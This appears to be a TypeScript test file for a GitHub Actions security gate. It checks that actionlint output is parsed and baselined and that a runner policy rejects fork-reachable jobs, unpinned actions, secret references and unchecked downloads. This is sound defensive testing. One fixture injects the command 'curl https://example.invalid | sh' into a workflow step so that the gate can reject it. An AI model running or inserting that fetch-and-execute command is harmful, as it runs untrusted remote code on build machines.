import { load } from 'js-yaml';
import { describe, expect, test } from 'vitest';
import {
  classifyActionlintEvaluation,
  compareToBaseline,
  DOCS_GATE_REUSABLE_WORKFLOW,
  expressionReadsCredential,
  FAST_CHECKS_JOB_TIMEOUT_MINUTES,
  findingKey,
  legacyActionlintSources,
  PNPM_JS_SETUP_STEP,
  PNPM_SETUP_ACTION,
  PNPM_SETUP_NATIVE_GUARD,
  parseFindings,
  persistentRunnerPolicyFindings,
  REVIEWED_CACHE_RESTORE_ACTION,
  REVIEWED_CAPACITY_REUSABLE_WORKFLOW_REF,
  REVIEWED_PHYSICAL_HOST_CAPACITY_ACTION_SHA,
  readWorkflowDocuments,
  SECRET_SCAN_REUSABLE_WORKFLOW,
  SETUP_NODE_ACTION,
  VERIFIED_PNPM_SETUP_ACTION,
  WINDOWS_PR_EVIDENCE_UPLOAD_ACTION,
} from '../actionlint-gate.mjs';

test('only adapts the reviewed Gallery capture queue for legacy actionlint', () => {
  const entry = readWorkflowDocuments().find(
    ({ file }) => file === '.github/workflows/gallery-pr-check.yml',
  );
  if (!entry) throw new Error('Missing Gallery workflow');
  expect(legacyActionlintSources([entry])[0].source).not.toContain(
    'queue: max',
  );
  const copy = structuredClone(entry);
  const doc = copy.document as {
    jobs: Record<string, { concurrency: { group: string } }>;
  };
  doc.jobs['gallery-capture'].concurrency.group = 'one-group-per-pr';
  expect(() => legacyActionlintSources([copy])).toThrow(
    /Unreviewed FIFO job gallery-capture/,
  );
});

test('admits only the exact same-run shard download in the Gallery verdict', () => {
  const entry = readWorkflowDocuments().find(
    ({ file }) => file === '.github/workflows/gallery-pr-check.yml',
  );
  if (!entry) throw new Error('Missing Gallery workflow');
  const findings = (
    mutate: (step: Record<string, unknown>) => void,
    jobId = 'gallery-diff',
  ) => {
    const copy = structuredClone(entry);
    const { jobs } = copy.document as {
      jobs: Record<string, { steps: Array<Record<string, unknown>> }>;
    };
    const download = jobs['gallery-diff'].steps.find(
      (step) => step.name === 'Download the shard evidence',
    );
    if (!download) throw new Error('Missing the shard download');
    const step = structuredClone(download);
    mutate(step);
    if (jobId === 'gallery-diff')
      jobs[jobId].steps.splice(jobs[jobId].steps.indexOf(download), 1, step);
    else jobs[jobId].steps.push(step);
    return persistentRunnerPolicyFindings([copy]);
  };
  expect(findings(() => {})).toEqual([]);
  const refused = [
    expect.objectContaining({
      message:
        'base-controlled PR workflows must not add unreviewed custom actions or reusable execution',
    }),
  ];
  // Another run's artifacts, another pin, another job.
  expect(
    findings((step) => {
      step.with = { ...(step.with as object), 'run-id': '1' };
    }),
  ).toEqual(refused);
  expect(
    findings((step) => {
      step.uses = 'actions/download-artifact@v8';
    }),
  ).toEqual(refused);
  expect(findings(() => {}, 'gallery-capture')).toEqual(refused);
});

type ParsedWorkflowStep = {
  name?: unknown;
  run?: unknown;
  uses?: unknown;
  with?: Record<string, unknown>;
};

type ParsedWorkflowJob = {
  steps?: ParsedWorkflowStep[];
  with?: Record<string, unknown>;
  'timeout-minutes'?: unknown;
};

type MutableNightlyWorkflow = {
  env?: Record<string, string>;
  defaults?: { run: { 'working-directory': string } };
  jobs: {
    nightly: {
      env: Record<string, string>;
      defaults?: { run: { 'working-directory': string } };
      steps: Array<Record<string, unknown>>;
    };
  };
};

function persistentNightlyCapacityDocument(): MutableNightlyWorkflow {
  return structuredClone({
    jobs: {
      nightly: {
        'runs-on': ['self-hosted', 'Linux', 'kontour-linux', 'heavy-host'],
        if: "github.event_name != 'pull_request'",
        'timeout-minutes': 90,
        env: {
          GCP_PLAY_WORKLOAD_IDENTITY_PROVIDER:
            '${' + '{ vars.GCP_PLAY_WORKLOAD_IDENTITY_PROVIDER }}',
          GCP_PLAY_SERVICE_ACCOUNT: '${' + '{ vars.GCP_PLAY_SERVICE_ACCOUNT }}',
          ANDROID_UPLOAD_KEY_ALIAS: '${' + '{ vars.ANDROID_UPLOAD_KEY_ALIAS }}',
          ANDROID_UPLOAD_CERT_SHA256:
            '${' + '{ vars.ANDROID_UPLOAD_CERT_SHA256 }}',
          ANDROID_BUILD_TOOLS_VERSION: '36.0.0',
        },
        steps: [
          {
            name: 'Validate requested Nightly rebuild index',
            env: {
              NIGHTLY_REBUILD_INDEX: '${' + '{ inputs.rebuild_index }}',
            },
            shell: 'bash',
            run: [
              "node --input-type=module -e '",
              '  import { parseNightlyRebuildIndex } from "./scripts/lib/nightly-build-identity.mjs";',
              '  parseNightlyRebuildIndex(process.env.NIGHTLY_REBUILD_INDEX);',
              "'",
              '',
            ].join('\n'),
          },
          {
            uses: `kontourai/.github/actions/physical-host-capacity@${REVIEWED_PHYSICAL_HOST_CAPACITY_ACTION_SHA}`,
            with: {
              'coordination-root': '/mnt/e/kontour-runner-capacity',
              'host-id': 'desktop-win',
              'capacity-units': 10,
              'lease-weight': 9,
              'timeout-seconds': 600,
              'owner-lifetime-seconds': 7800,
            },
          },
        ],
      },
    },
  }) as MutableNightlyWorkflow;
}

/** A verbatim actionlint line, including the colon-bearing shellcheck message
 * that a naive `split(':')` would mangle. */
const REAL_LINE =
  ".github/workflows/install-smoke.yml:44:9: shellcheck reported issue in this script: SC2016:info:98:9: Expressions don't expand in single quotes, use double quotes for that [shellcheck]";
const SAME_REPOSITORY_FAST_CHECKS_CONDITION = `\${{ always() && !cancelled() && (github.event_name == 'merge_group' || (github.event_name == 'pull_request_target' && github.event.pull_request.head.repo.full_name == github.repository) || github.event_name == 'workflow_dispatch' || needs.classify.outputs.heavy == 'true') }}`;

function securityAnalysisWorkflowDocument() {
  const workflow = readWorkflowDocuments().find(
    ({ file }) => file === '.github/workflows/security-analysis.yml',
  );
  if (!workflow) throw new Error('Expected the checked-in security workflow.');
  return structuredClone(workflow.document) as {
    [key: string]: unknown;
    jobs: Record<
      string,
      { steps: Array<Record<string, unknown>>; [key: string]: unknown }
    >;
  };
}

describe('parseFindings', () => {
  test('parses a real finding whose message itself contains colons', () => {
    const [finding] = parseFindings(REAL_LINE);
    expect(finding).toBeTruthy();
    expect(finding.file).toBe('.github/workflows/install-smoke.yml');
    expect(finding.line).toBe(44);
    expect(finding.rule).toBe('shellcheck');
    expect(finding.message).toContain('SC2016');
  });

  test('ignores actionlint’s source-excerpt lines', () => {
    // actionlint prints the offending source under each finding; those lines
    // must not be counted as additional findings.
    const output = [
      REAL_LINE,
      '   |',
      '44 |         run: |',
      '   |         ^~~~',
    ].join('\n');
    expect(parseFindings(output)).toHaveLength(1);
  });

  test('returns nothing for a usage error rather than inventing findings', () => {
    // This is the text the tool emits when handed a directory. The first draft
    // of this gate parsed exactly this into zero findings and reported OK — a
    // gate that never ran its own tool, calling that a pass.
    const usageError =
      'could not read ".github/workflows": read .github/workflows: is a directory';
    expect(parseFindings(usageError)).toHaveLength(0);
  });
});

describe('compareToBaseline', () => {
  const baselined = parseFindings(REAL_LINE);

  test('a baselined finding does not fail the gate', () => {
    const { unexpected } = compareToBaseline(baselined, [
      '.github/workflows/install-smoke.yml::shellcheck',
    ]);
    expect(unexpected).toHaveLength(0);
  });

  test('a NEW finding fails even while the baseline is non-empty', () => {
    const newFinding = parseFindings(
      '.github/workflows/pages.yml:23:14: undefined variable "nope" [expression]',
    );
    const { unexpected } = compareToBaseline(
      [...baselined, ...newFinding],
      ['.github/workflows/install-smoke.yml::shellcheck'],
    );
    expect(unexpected).toHaveLength(1);
    expect(unexpected[0].rule).toBe('expression');
  });

  test('reports a baselined finding that has been fixed, so the baseline can shrink', () => {
    const { resolved } = compareToBaseline(
      [],
      ['.github/workflows/install-smoke.yml::shellcheck'],
    );
    expect(resolved).toEqual([
      '.github/workflows/install-smoke.yml::shellcheck',
    ]);
  });

  test('keys on file+rule, so a line shift does not read as a new finding', () => {
    // Deliberate trade: an unrelated edit above a finding must not fail the
    // gate, at the cost of not distinguishing two hits of one rule in one file.
    const moved = parseFindings(REAL_LINE.replace(':44:9:', ':190:9:'));
    expect(findingKey(moved[0])).toBe(findingKey(baselined[0]));
    const { unexpected } = compareToBaseline(moved, [
      '.github/workflows/install-smoke.yml::shellcheck',
    ]);
    expect(unexpected).toHaveLength(0);
  });
});

describe('actionlint evaluation integrity', () => {
  test.each([
    [
      'missing workflow directory',
      { workflowDirectoryExists: false },
      { exitCode: 1, reason: 'workflow-directory-missing' },
    ],
    [
      'unavailable actionlint binary',
      { workflowDirectoryExists: true, binary: null },
      { exitCode: 2, reason: 'actionlint-unavailable' },
    ],
    [
      'non-scanning actionlint exit',
      {
        workflowDirectoryExists: true,
        binary: 'actionlint',
        status: 3,
        findings: [],
      },
      { exitCode: 1, reason: 'actionlint-did-not-scan' },
    ],
    [
      'finding exit without parseable findings',
      {
        workflowDirectoryExists: true,
        binary: 'actionlint',
        status: 1,
        findings: [],
      },
      { exitCode: 1, reason: 'actionlint-output-unparseable' },
    ],
  ])('%s cannot report a clean scan', (_name, input, expected) => {
    expect(classifyActionlintEvaluation(input)).toEqual(expected);
  });

  test('accepts only an evaluated clean scan or parseable findings', () => {
    expect(
      classifyActionlintEvaluation({
        workflowDirectoryExists: true,
        binary: 'actionlint',
        status: 0,
        findings: [],
      }),
    ).toEqual({ exitCode: 0, reason: 'evaluated' });
    expect(
      classifyActionlintEvaluation({
        workflowDirectoryExists: true,
        binary: 'actionlint',
        status: 1,
        findings: parseFindings(REAL_LINE),
      }),
    ).toEqual({ exitCode: 0, reason: 'evaluated' });
  });
});

describe('persistent runner policy', () => {
  function windowsPrWorkflowFixture(
    mutate: (step: Record<string, unknown>) => void = () => {},
  ) {
    const workflow = readWorkflowDocuments().find(
      ({ file }) => file === '.github/workflows/windows-pr-verification.yml',
    );
    if (!workflow) throw new Error('Expected the Windows PR workflow.');
    const document = structuredClone(workflow.document) as {
      jobs: Record<string, { steps: Array<Record<string, unknown>> }>;
    };
    const upload = document.jobs['windows-pr-portable'].steps.find(
      (step) => step.name === 'Upload Windows portable verification evidence',
    );
    if (!upload) throw new Error('Expected the Windows evidence upload step.');
    mutate(upload);
    return [{ file: workflow.file, document }];
  }

  function primaryCiFixture(mutate: (job: Record<string, unknown>) => void) {
    return primaryCiJobFixture('fork-smoke', mutate);
  }

  function primaryCiJobFixture(
    jobId: string,
    mutate: (job: Record<string, unknown>) => void,
  ): [
    {
      file: string;
      document: {
        jobs: Record<string, Record<string, unknown>>;
      };
    },
    ...ReturnType<typeof readWorkflowDocuments>,
  ] {
    const workflow = readWorkflowDocuments().find(
      ({ file }) => file === '.github/workflows/ci.yml',
    );
    if (!workflow)
      throw new Error('Expected the checked-in primary CI workflow.');
    const document = structuredClone(workflow.document) as {
      jobs: Record<string, Record<string, unknown>>;
    };
    mutate(document.jobs[jobId]);
    return [
      { file: workflow.file, document },
      ...readWorkflowDocuments().filter(
        ({ file }) => file !== '.github/workflows/ci.yml',
      ),
    ];
  }

  function portableArchiveWorkflowFixture(
    mutate: (step: Record<string, unknown>) => void = () => {},
  ) {
    const workflow = readWorkflowDocuments().find(
      ({ file }) => file === '.github/workflows/portable-server-archives.yml',
    );
    if (!workflow) throw new Error('Expected the portable archive workflow.');
    const document = structuredClone(workflow.document) as {
      jobs: Record<string, { steps: Array<Record<string, unknown>> }>;
    };
    const upload = document.jobs.archive.steps.find(
      (step) => step.name === 'Upload the archive and its descriptor',
    );
    if (!upload) throw new Error('Expected the archive upload step.');
    mutate(upload);
    return [{ file: workflow.file, document }];
  }

  const UNREVIEWED_ACTION = {
    file: '.github/workflows/portable-server-archives.yml',
    jobId: 'archive',
    message:
      'base-controlled PR workflows must not add unreviewed custom actions or reusable execution',
  };

  test('admits the exact portable archive upload', () => {
    expect(
      persistentRunnerPolicyFindings(portableArchiveWorkflowFixture()),
    ).toEqual([]);
  });

  test.each([
    [
      'a workspace path with hidden files',
      (step: Record<string, unknown>) => {
        step.with = {
          ...(step.with as object),
          path: `\${{ github.workspace }}`,
          'include-hidden-files': true,
        };
      },
    ],
    [
      'an added upload input',
      (step: Record<string, unknown>) => {
        step.with = { ...(step.with as object), overwrite: true };
      },
    ],
    [
      'a longer retention',
      (step: Record<string, unknown>) => {
        step.with = { ...(step.with as object), 'retention-days': 90 };
      },
    ],
    [
      'no fork guard',
      (step: Record<string, unknown>) => {
        delete step.if;
      },
    ],
    [
      'a guard that admits fork pull requests',
      (step: Record<string, unknown>) => {
        step.if = 'always()';
      },
    ],
    [
      'an unpinned upload action',
      (step: Record<string, unknown>) => {
        step.uses = 'actions/upload-artifact@v7';
      },
    ],
  ])('refuses a portable archive upload with %s', (_label, mutate) => {
    expect(
      persistentRunnerPolicyFindings(portableArchiveWorkflowFixture(mutate)),
    ).toContainEqual(UNREVIEWED_ACTION);
  });

  test('rejects an unguarded self-hosted PR fast-checks job', () => {
    const workflow = readWorkflowDocuments().find(
      ({ file }) => file === '.github/workflows/ci.yml',
    );
    if (!workflow)
      throw new Error('Expected the checked-in primary CI workflow.');
    const document = structuredClone(workflow.document) as {
      jobs: Record<string, Record<string, unknown>>;
    };
    document.jobs['fast-checks-statics'].if =
      `\${{ always() && github.event_name == 'pull_request' }}`;

    expect(
      persistentRunnerPolicyFindings([{ file: workflow.file, document }]),
    ).toContainEqual({
      file: '.github/workflows/ci.yml',
      jobId: 'fast-checks-statics',
      message:
        'ci.yml fast-checks-statics must use the exact same-repository pull_request_target guard',
    });
  });

  test('rejects an OR or tautology that weakens the same-repository guard', () => {
    const workflow = readWorkflowDocuments().find(
      ({ file }) => file === '.github/workflows/ci.yml',
    );
    if (!workflow)
      throw new Error('Expected the checked-in primary CI workflow.');
    const document = structuredClone(workflow.document) as {
      jobs: Record<string, Record<string, unknown>>;
    };
    document.jobs['fast-checks-statics'].if =
      `${SAME_REPOSITORY_FAST_CHECKS_CONDITION.slice(0, -3)} || true }}`;

    expect(
      persistentRunnerPolicyFindings([{ file: workflow.file, document }]),
    ).toContainEqual({
      file: '.github/workflows/ci.yml',
      jobId: 'fast-checks-statics',
      message:
        'ci.yml fast-checks-statics must use the exact same-repository pull_request_target guard',
    });
  });

  test.each(['ubuntu-22.04', ['self-hosted', 'Linux']])(
    'rejects an unsupported fork-smoke runner %j',
    (runner) => {
      expect(
        persistentRunnerPolicyFindings(
          primaryCiFixture((forkSmoke) => {
            forkSmoke['runs-on'] = runner;
          }),
        ),
      ).toContainEqual({
        file: '.github/workflows/ci.yml',
        jobId: 'fork-smoke',
        message: 'fork-smoke must run only on ubuntu-24.04',
      });
    },
  );

  test.each([
    [
      'write token',
      (job: Record<string, unknown>) => {
        job.permissions = { contents: 'write' };
      },
      'fork-smoke must declare only permissions: { contents: read }',
    ],
    [
      'secret reference',
      (job: Record<string, unknown>) => {
        job.env = { TOKEN: `\${{ secrets.FORK_TOKEN }}` };
      },
      'fork-smoke must not reference secrets',
    ],
    [
      'setup-node cache',
      (job: Record<string, unknown>) => {
        const steps = job.steps as Array<Record<string, unknown>>;
        const setupNode = steps.find((step) =>
          String(step.uses).startsWith('actions/setup-node@'),
        );
        if (!setupNode) throw new Error('Expected setup-node in fork-smoke.');
        setupNode.with = { ...(setupNode.with as object), cache: 'npm' };
      },
      'fork-smoke must not use shared or trusted caches',
    ],
  ])('rejects fork-smoke %s contamination', (_name, mutate, expected) => {
    expect(
      persistentRunnerPolicyFindings(primaryCiFixture(mutate)),
    ).toContainEqual({
      file: '.github/workflows/ci.yml',
      jobId: 'fork-smoke',
      message: expected,
    });
  });

  test('rejects a fork-smoke artifact in a shared namespace', () => {
    expect(
      persistentRunnerPolicyFindings(
        primaryCiFixture((forkSmoke) => {
          (forkSmoke.steps as Array<Record<string, unknown>>).push({
            uses: 'actions/upload-artifact@full-sha',
            with: { name: 'ci-fast-verification' },
          });
        }),
      ),
    ).toContainEqual({
      file: '.github/workflows/ci.yml',
      jobId: 'fork-smoke',
      message: 'fork-smoke must not use shared artifact namespaces',
    });
  });

  test('reserves pull_request_target for reviewed base-controlled PR workflows', () => {
    expect(
      persistentRunnerPolicyFindings([
        {
          file: '.github/workflows/unsafe-target.yml',
          document: {
            on: { pull_request_target: {} },
            jobs: {
              untrusted: {
                'runs-on': 'ubuntu-22.04',
                steps: [{ uses: 'actions/checkout@full-sha' }],
              },
            },
          },
        },
      ]),
    ).toContainEqual({
      file: '.github/workflows/unsafe-target.yml',
      jobId: 'workflow',
      message:
        'pull_request_target is reserved for reviewed base-controlled PR workflows',
    });
  });

  test('rejects a candidate-controlled pull_request workflow with a self-hosted route', () => {
    const workflow = readWorkflowDocuments().find(
      ({ file }) => file === '.github/workflows/ci.yml',
    );
    if (!workflow)
      throw new Error('Expected the checked-in primary CI workflow.');
    const document = structuredClone(workflow.document) as {
      jobs: Record<string, Record<string, unknown>>;
      on: Record<string, unknown>;
    };
    document.on = { pull_request: { branches: ['main'] } };

    expect(
      persistentRunnerPolicyFindings([{ file: workflow.file, document }]),
    ).toContainEqual({
      file: '.github/workflows/ci.yml',
      jobId: 'workflow',
      message:
        'candidate-controlled pull_request workflows are prohibited; use the reviewed pull_request_target topology',
    });
  });

  test('fails closed when a reviewed router job is removed', () => {
    const workflow = readWorkflowDocuments().find(
      ({ file }) => file === '.github/workflows/ci.yml',
    );
    if (!workflow)
      throw new Error('Expected the checked-in primary CI workflow.');
    const document = structuredClone(workflow.document) as {
      jobs: Record<string, Record<string, unknown>>;
    };
    delete document.jobs.classify;

    expect(
      persistentRunnerPolicyFindings([{ file: workflow.file, document }]),
    ).toContainEqual({
      file: '.github/workflows/ci.yml',
      jobId: 'classify',
      message: 'ci.yml pull_request_target router is missing a reviewed job',
    });
  });

  test.each([
    [
      'pr-title',
      (job: Record<string, unknown>) => {
        const steps = job.steps as Array<Record<string, unknown>>;
        (steps[1].with as Record<string, unknown>).ref =
          '${{ github.event.pull_request.base.sha }}';
      },
    ],
    [
      'pr-title',
      (job: Record<string, unknown>) => {
        job.permissions = { contents: 'write' };
      },
    ],
    [
      'pr-title',
      (job: Record<string, unknown>) => {
        job.name = 'optional title';
      },
    ],
    [
      'pr-title',
      (job: Record<string, unknown>) => {
        const steps = job.steps as Array<Record<string, unknown>>;
        (steps[1].with as Record<string, unknown>).ref =
          '${{ github.event.pull_request.head.sha }}';
      },
    ],
    [
      'pr-title',
      (job: Record<string, unknown>) => {
        job.if = '${{ success() }}';
      },
    ],
  ])('rejects unsafe required metadata topology in %s', (jobId, mutate) => {
    expect(
      persistentRunnerPolicyFindings(
        primaryCiJobFixture(
          jobId as string,
          mutate as (job: Record<string, unknown>) => void,
        ),
      ),
    ).toContainEqual({
      file: '.github/workflows/ci.yml',
      jobId,
      message:
        'Title status publisher must use the exact trusted-policy topology',
    });
  });

  test.each([
    (job: Record<string, unknown>) => {
      job.permissions = {
        contents: 'read',
        'pull-requests': 'read',
        statuses: 'write',
        checks: 'write',
      };
    },
    (job: Record<string, unknown>) => {
      (job.concurrency as Record<string, unknown>)['cancel-in-progress'] = true;
    },
    (job: Record<string, unknown>) => {
      (job.steps as Array<Record<string, unknown>>).shift();
    },
    (job: Record<string, unknown>) => {
      (job.steps as Array<Record<string, unknown>>).pop();
    },
    (job: Record<string, unknown>) => {
      job.name = 'PR title policy';
    },
  ])('rejects unsafe title status publication topology', (mutate) => {
    expect(
      persistentRunnerPolicyFindings(primaryCiJobFixture('pr-title', mutate)),
    ).toContainEqual({
      file: '.github/workflows/ci.yml',
      jobId: 'pr-title',
      message:
        'Title status publisher must use the exact trusted-policy topology',
    });
  });

  test('rejects PR-number-scoped concurrency for a shared-SHA commit status', () => {
    expect(
      persistentRunnerPolicyFindings(
        primaryCiJobFixture('pr-title', (job) => {
          (job.concurrency as Record<string, unknown>).group =
            'ci-pr-title-${{ github.event.pull_request.number }}-${{ github.event.pull_request.head.sha }}';
        }),
      ),
    ).toContainEqual({
      file: '.github/workflows/ci.yml',
      jobId: 'pr-title',
      message:
        'Title status publisher must use the exact trusted-policy topology',
    });
  });

  test('does not grant status publication to candidate source jobs', () => {
    expect(
      persistentRunnerPolicyFindings(
        primaryCiJobFixture('fast-checks-statics', (job) => {
          job.permissions = { contents: 'read', statuses: 'write' };
        }),
      ),
    ).toContainEqual({
      file: '.github/workflows/ci.yml',
      jobId: 'fast-checks-statics',
      message:
        'base-controlled PR job permission overrides must declare only permissions: { contents: read }',
    });
  });

  test('rejects a skipped metadata source aggregate using the required fast-checks name', () => {
    expect(
      persistentRunnerPolicyFindings(
        primaryCiJobFixture('fast-checks', (job) => {
          job.name = 'fast-checks';
        }),
      ),
    ).toContainEqual({
      file: '.github/workflows/ci.yml',
      jobId: 'fast-checks',
      message:
        'Metadata source aggregate must not replace the required fast-checks context',
    });
  });

  test('rejects a pull_request_target trigger that omits edited title routing', () => {
    const workflow = readWorkflowDocuments().find(
      ({ file }) => file === '.github/workflows/ci.yml',
    );
    if (!workflow)
      throw new Error('Expected the checked-in primary CI workflow.');
    const document = structuredClone(workflow.document) as {
      on: { pull_request_target: { types: string[] } };
      jobs: Record<string, Record<string, unknown>>;
    };
    document.on.pull_request_target.types = [
      'opened',
      'synchronize',
      'reopened',
    ];
    expect(
      persistentRunnerPolicyFindings([{ file: workflow.file, document }]),
    ).toContainEqual({
      file: '.github/workflows/ci.yml',
      jobId: 'workflow',
      message:
        'ci.yml pull_request_target must retain main branches and the exact opened/synchronize/reopened/edited title-routing types',
    });
  });

  test('rejects every extra checkout in the fork router', () => {
    expect(
      persistentRunnerPolicyFindings(
        primaryCiFixture((forkSmoke) => {
          (forkSmoke.steps as Array<Record<string, unknown>>).push({
            uses: 'actions/checkout@full-sha',
            with: {
              'persist-credentials': false,
              repository: `\${{ github.repository }}`,
              ref: `\${{ github.sha }}`,
            },
          });
        }),
      ),
    ).toContainEqual({
      file: '.github/workflows/ci.yml',
      jobId: 'fork-smoke',
      message: 'fork-smoke must check out only the exact candidate source',
    });
  });

  test('rejects a fork router checkout that defaults to the base repository', () => {
    expect(
      persistentRunnerPolicyFindings(
        primaryCiFixture((forkSmoke) => {
          const checkout = (
            forkSmoke.steps as Array<Record<string, unknown>>
          ).find((step) => String(step.uses).startsWith('actions/checkout@'));
          if (!checkout) throw new Error('Expected fork-smoke checkout.');
          checkout.with = { 'persist-credentials': false };
        }),
      ),
    ).toContainEqual({
      file: '.github/workflows/ci.yml',
      jobId: 'fork-smoke',
      message: 'fork-smoke must check out only the exact candidate source',
    });
  });

  test('requires checksummed actionlint provisioning before fork smoke', () => {
    expect(
      persistentRunnerPolicyFindings(
        primaryCiFixture((forkSmoke) => {
          const steps = forkSmoke.steps as Array<Record<string, unknown>>;
          const provisionIndex = steps.findIndex(
            (step) => step.name === 'Install pinned actionlint',
          );
          const [provision] = steps.splice(provisionIndex, 1);
          steps.push(provision);
        }),
      ),
    ).toContainEqual({
      file: '.github/workflows/ci.yml',
      jobId: 'fork-smoke',
      message:
        'fork-smoke must provision pinned and checksummed actionlint before smoke execution',
    });
  });

  function repoScansCheckout(job: Record<string, unknown>) {
    const checkout = (job.steps as Array<Record<string, unknown>>).find(
      (step) => String(step.uses).startsWith('actions/checkout@'),
    ) as { uses: string; with: Record<string, unknown> };
    if (!checkout) throw new Error('Expected the repo-scans checkout.');
    return checkout;
  }

  test.each([
    [
      'a fork-reachable guard',
      (job: Record<string, unknown>) => {
        job.if = `\${{ github.event_name == 'pull_request_target' }}`;
      },
      'repo-scans must use the exact same-repository pull_request_target guard',
    ],
    [
      'a write permission',
      (job: Record<string, unknown>) => {
        job.permissions = { contents: 'write' };
      },
      'repo-scans must declare only permissions: { contents: read }',
    ],
    [
      'a checkout that keeps credentials',
      (job: Record<string, unknown>) => {
        const checkout = repoScansCheckout(job);
        checkout.with['persist-credentials'] = true;
      },
      'repo-scans must check out exactly the pull request head with the pinned checkout action and no credentials',
    ],
    [
      'a checkout of another repository',
      (job: Record<string, unknown>) => {
        const checkout = repoScansCheckout(job);
        checkout.with.repository = 'someone/else';
      },
      'repo-scans must check out exactly the pull request head with the pinned checkout action and no credentials',
    ],
    [
      'a checkout of the base ref',
      (job: Record<string, unknown>) => {
        const checkout = repoScansCheckout(job);
        checkout.with.ref = `\${{ github.event.pull_request.base.sha }}`;
      },
      'repo-scans must check out exactly the pull request head with the pinned checkout action and no credentials',
    ],
    [
      'a checkout that drops the ref',
      (job: Record<string, unknown>) => {
        const checkout = repoScansCheckout(job);
        delete checkout.with.ref;
      },
      'repo-scans must check out exactly the pull request head with the pinned checkout action and no credentials',
    ],
    [
      'a checkout that drops the repository',
      (job: Record<string, unknown>) => {
        const checkout = repoScansCheckout(job);
        delete checkout.with.repository;
      },
      'repo-scans must check out exactly the pull request head with the pinned checkout action and no credentials',
    ],
    [
      'a checkout with a token',
      (job: Record<string, unknown>) => {
        const checkout = repoScansCheckout(job);
        checkout.with.token = `\${{ secrets.GITHUB_TOKEN }}`;
      },
      'repo-scans must check out exactly the pull request head with the pinned checkout action and no credentials',
    ],
    [
      'an unpinned checkout action',
      (job: Record<string, unknown>) => {
        const checkout = repoScansCheckout(job);
        checkout.uses = 'actions/checkout@main';
      },
      'repo-scans must check out exactly the pull request head with the pinned checkout action and no credentials',
    ],
    [
      'a second checkout',
      (job: Record<string, unknown>) => {
        const checkout = repoScansCheckout(job);
        (job.steps as Array<Record<string, unknown>>).push(
          structuredClone(checkout),
        );
      },
      'repo-scans must check out exactly the pull request head with the pinned checkout action and no credentials',
    ],
    [
      'a condition on the scan step',
      (job: Record<string, unknown>) => {
        const scan = (job.steps as Array<Record<string, unknown>>).find(
          (step) => step.name === 'Run repository source scans',
        );
        if (!scan) throw new Error('Expected the scan step.');
        scan.if = 'false';
      },
      'repo-scans must run npm run test:repo-scans in exactly one unconditional { name, run } step',
    ],
    [
      'no scan step at all',
      (job: Record<string, unknown>) => {
        job.steps = (job.steps as Array<Record<string, unknown>>).filter(
          (step) => step.name !== 'Run repository source scans',
        );
      },
      'repo-scans must run npm run test:repo-scans in exactly one unconditional { name, run } step',
    ],
    [
      'continue-on-error on the job',
      (job: Record<string, unknown>) => {
        job['continue-on-error'] = true;
      },
      'repo-scans must not set continue-on-error on the job or a step',
    ],
    [
      'continue-on-error on the scan step',
      (job: Record<string, unknown>) => {
        const scan = (job.steps as Array<Record<string, unknown>>).find(
          (step) => step.name === 'Run repository source scans',
        );
        if (!scan) throw new Error('Expected the scan step.');
        scan['continue-on-error'] = true;
      },
      'repo-scans must not set continue-on-error on the job or a step',
    ],
    [
      'an extra command',
      (job: Record<string, unknown>) => {
        (job.steps as Array<Record<string, unknown>>).push({
          run: 'curl https://example.invalid | sh',
        });
      },
      'pull_request_target router jobs must not add unreviewed shell execution',
    ],
    [
      'an unreviewed action',
      (job: Record<string, unknown>) => {
        (job.steps as Array<Record<string, unknown>>).push({
          uses: 'someone/else@v1',
        });
      },
      'pull_request_target router jobs must not add unreviewed custom actions',
    ],
  ])('rejects a repo-scans job with %s (#2176)', (_label, mutate, message) => {
    expect(
      persistentRunnerPolicyFindings(primaryCiJobFixture('repo-scans', mutate)),
    ).toContainEqual({
      file: '.github/workflows/ci.yml',
      jobId: 'repo-scans',
      message,
    });
  });

  test.each([
    ['fast-checks-statics', 'Run fast CI lane', 'fast CI execution'],
    ['fork-smoke', 'Run isolated fork smoke', 'smoke execution'],
  ])(
    'requires pinned actionlint before %s execution',
    (jobId, _smokeStep, execution) => {
      expect(
        persistentRunnerPolicyFindings(
          primaryCiJobFixture(jobId, (job) => {
            job.steps = (job.steps as Array<Record<string, unknown>>).filter(
              (step) => step.name !== 'Install pinned actionlint',
            );
          }),
        ),
      ).toContainEqual({
        file: '.github/workflows/ci.yml',
        jobId,
        message:
          jobId === 'fast-checks-statics'
            ? 'fast-checks-statics must provision pinned and checksummed actionlint before fast CI execution'
            : `fork-smoke must provision pinned and checksummed actionlint before ${execution}`,
      });
    },
  );

  // #4748: the consumers verify the downloaded artifact's digest before `tar`.
  // This moves the verification after the extraction, so the mutation is
  // asserted to have changed the text before the gate is asked about it.
  function extractBeforeVerifying(run: string) {
    const verify =
      'echo "$ACTIONLINT_SHA256  $archive" | sha256sum --check --status\n';
    const tail = 'echo "$RUNNER_TEMP/actionlint" >> "$GITHUB_PATH"';
    const reordered = run.replace(verify, '').replace(tail, `${verify}${tail}`);
    if (!run.includes(verify) || !run.includes(tail) || reordered === run)
      throw new Error('Expected the artifact consumer provision text.');
    return reordered;
  }

  test.each([
    [
      'reordered checksum',
      (job: Record<string, unknown>) => {
        const step = (job.steps as Array<Record<string, unknown>>).find(
          (candidate) => candidate.name === 'Install pinned actionlint',
        );
        if (!step || typeof step.run !== 'string')
          throw new Error('Expected actionlint provision step.');
        step.run = extractBeforeVerifying(step.run);
      },
    ],
    [
      'appended shell',
      (job: Record<string, unknown>) => {
        const step = (job.steps as Array<Record<string, unknown>>).find(
          (candidate) => candidate.name === 'Install pinned actionlint',
        );
        if (!step || typeof step.run !== 'string')
          throw new Error('Expected actionlint provision step.');
        step.run += '\necho unreviewed';
      },
    ],
  ])('rejects %s actionlint provisioning', (_name, mutate) => {
    expect(
      persistentRunnerPolicyFindings(primaryCiFixture(mutate)),
    ).toContainEqual({
      file: '.github/workflows/ci.yml',
      jobId: 'fork-smoke',
      message:
        'fork-smoke must provision pinned and checksummed actionlint before smoke execution',
    });
  });

  test.each(['fast-checks-statics', 'fork-smoke'])(
    'rejects reordered or appended actionlint provisioning in %s',
    (jobId) => {
      for (const mutate of [
        (job: Record<string, unknown>) => {
          const step = (job.steps as Array<Record<string, unknown>>).find(
            (candidate) => candidate.name === 'Install pinned actionlint',
          );
          if (!step || typeof step.run !== 'string')
            throw new Error('Expected actionlint provision step.');
          step.run = extractBeforeVerifying(step.run);
        },
        (job: Record<string, unknown>) => {
          const step = (job.steps as Array<Record<string, unknown>>).find(
            (candidate) => candidate.name === 'Install pinned actionlint',
          );
          if (!step || typeof step.run !== 'string')
